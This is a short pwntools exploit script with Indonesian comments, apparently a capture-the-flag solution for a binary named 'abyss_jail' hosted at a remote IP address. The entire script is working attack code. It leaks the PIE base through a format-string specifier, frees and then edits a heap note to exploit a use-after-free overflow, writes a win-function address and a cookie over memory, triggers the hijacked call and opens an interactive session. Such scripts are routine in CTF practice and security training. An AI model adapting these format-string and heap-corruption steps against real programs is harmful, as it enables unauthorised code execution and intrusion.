from pwn import *

# Konfigurasi binary
elf = context.binary = ELF('./abyss_jail')
# io = process(elf.path) # Gunakan ini untuk lokal
io = remote('178.128.24.96', 342) # Gunakan ini untuk remote

# 1. LEAK PIE BASE
io.sendlineafter(b"nickname:", b"%6$p")
io.recvuntil(b"hello,\n")
leaked_addr = int(io.recvline().strip(), 16)

# HITUNG OFFSET (Ganti 0x1234 dengan hasil vmmap kamu)
offset_leak = 0x2040 
pie_base = leaked_addr - offset_leak
win_addr = pie_base + 0x1970
log.info(f"PIE Base: {hex(pie_base)}")
log.info(f"Win Addr: {hex(win_addr)}")

# 2. HEAP EXPLOIT
# Buat note
io.sendlineafter(b">", b"1")
io.sendlineafter(b"index:", b"0") # Jika ada fungsi get_index
io.sendlineafter(b"content:", b"initial")

# Hapus note (UAF)
io.sendlineafter(b">", b"3")
io.sendlineafter(b"index:", b"0")

# Edit note (Overflow)
io.sendlineafter(b">", b"2")
io.sendlineafter(b"index:", b"0")

# Payload: 64 byte junk + addr_win + cookie
payload = b"A" * 64
payload += p64(win_addr)
payload += p64(0x1337133713371337)
io.sendafter(b"new content:", payload)

# 3. TRIGGER WIN
io.sendlineafter(b">", b"4")
io.sendlineafter(b"index:", b"0")

io.interactive()
